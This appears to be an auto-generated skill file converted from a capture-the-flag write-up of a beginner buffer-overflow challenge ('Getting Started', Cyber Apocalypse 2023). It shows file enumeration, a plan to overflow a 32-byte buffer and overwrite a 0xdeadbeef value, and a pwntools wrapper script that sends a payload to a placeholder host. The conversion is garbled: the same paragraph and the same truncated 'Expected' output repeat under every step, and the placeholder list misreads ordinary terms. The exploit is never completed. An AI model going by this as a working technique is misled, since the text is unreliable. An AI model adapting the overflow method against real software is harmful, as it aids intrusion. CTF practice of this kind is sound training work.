---
id: challenge-getting-started-29d216
name: Getting Started
description: Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: pwn
triggers: [getting started, buffer_overflow, cyber apocalypse 2023, getting, started]
tools: [python, pwntools, file]
artifacts: [.zip, .so, .txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: siunam321-ctf-writeups-432ab0064cdb
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Getting Started

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-432ab0064cdb.json` (`TECH-14207527C93387AE`)
**Source validation:** `imported`

## When to use

- Getting Started
- buffer_overflow
- Cyber Apocalypse 2023

## Steps

### 1. Enumeration

In this challenge, we can download a file: In here, we see glibc directory, which stores necessary libc files for the gs binary. Then, the wrapper.py is the exploit Python script: The gs binary is a 64-bit ELF executable, it's dynamically linked and not stripped: We can try to run it: In here, we need to fill the 32-byte buffer, overwrite the alginment address and the "target's" 0xdeadbeef value. To do so, I'll first send 32 bytes of "A": As you can see, we've filled 32 bytes of 41 ("A" in hex).

```bash
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Pwn/Getting-Started)-[2023.03.19|13:20:52(HKT)]
└> file pwn_getting_started.zip
pwn_getting_started.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Pwn/Getting-Started)-[2023.03.19|13:20:57(HKT)]
└> unzip pwn_getting_started.zip
Archive:  pwn_getting_started.zip
   creating: challenge/
   creating: challenge/glibc/
  inflating: challenge/glibc/ld-linux-x86-64.so.2
  inflating: challenge/glibc/libc.so.6
  inflating: challenge/wrapper.py
 extracting: challenge/flag.txt
  inflating: challenge/gs
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Pwn/Getting-Started/challenge)-[2023.03.19|13:23:43(HKT)] └> ./gs Stack frame layout | . | python3 -c "print('A' * 32)" | ./gs [...] >> [Addr] | [Value] -

### 2. Enumeration (command 2)

In this challenge, we can download a file: In here, we see glibc directory, which stores necessary libc files for the gs binary. Then, the wrapper.py is the exploit Python script: The gs binary is a 64-bit ELF executable, it's dynamically linked and not stripped: We can try to run it: In here, we need to fill the 32-byte buffer, overwrite the alginment address and the "target's" 0xdeadbeef value. To do so, I'll first send 32 bytes of "A": As you can see, we've filled 32 bytes of 41 ("A" in hex).

```bash
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Pwn/Getting-Started)-[2023.03.19|13:21:07(HKT)]
└> cd challenge
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Pwn/Getting-Started/challenge)-[2023.03.19|13:21:11(HKT)]
└> file *
flag.txt:   ASCII text
glibc:      directory
gs:         ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter ./glibc/ld-linux-x86-64.so.2, BuildID[sha1]=505eb225ba13a677aa5f00d5e3d840f63237871f, for GNU/Linux 3.2.0, not stripped
wrapper.py: Python script, ASCII text executable
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Pwn/Getting-Started/challenge)-[2023.03.19|13:23:43(HKT)] └> ./gs Stack frame layout | . | python3 -c "print('A' * 32)" | ./gs [...] >> [Addr] | [Value] -

### 3. Enumeration (command 3)

In this challenge, we can download a file: In here, we see glibc directory, which stores necessary libc files for the gs binary. Then, the wrapper.py is the exploit Python script: The gs binary is a 64-bit ELF executable, it's dynamically linked and not stripped: We can try to run it: In here, we need to fill the 32-byte buffer, overwrite the alginment address and the "target's" 0xdeadbeef value. To do so, I'll first send 32 bytes of "A": As you can see, we've filled 32 bytes of 41 ("A" in hex).

```python
#!/usr/bin/python3.8

'''
You need to install pwntools to run the script.
To run the script: python3 ./wrapper.py
'''

# Library
from pwn import *

# Open connection
IP   = '0.0.0.0' # Change this
PORT = 1337      # Change this

r    = remote(IP, PORT)

# Craft payload
payload = b'A' * 10 # Change the number of "A"s

# Send payload
r.sendline(payload)

# Read flag
success(f'Flag --> {r.recvline_contains(b"HTB").strip().decode()}')
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Pwn/Getting-Started/challenge)-[2023.03.19|13:23:43(HKT)] └> ./gs Stack frame layout | . | python3 -c "print('A' * 32)" | ./gs [...] >> [Addr] | [Value] -

## Placeholders to review

`HKT`, `LSB`, `SYSV`, `GNU`, `PORT`, `HTB`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
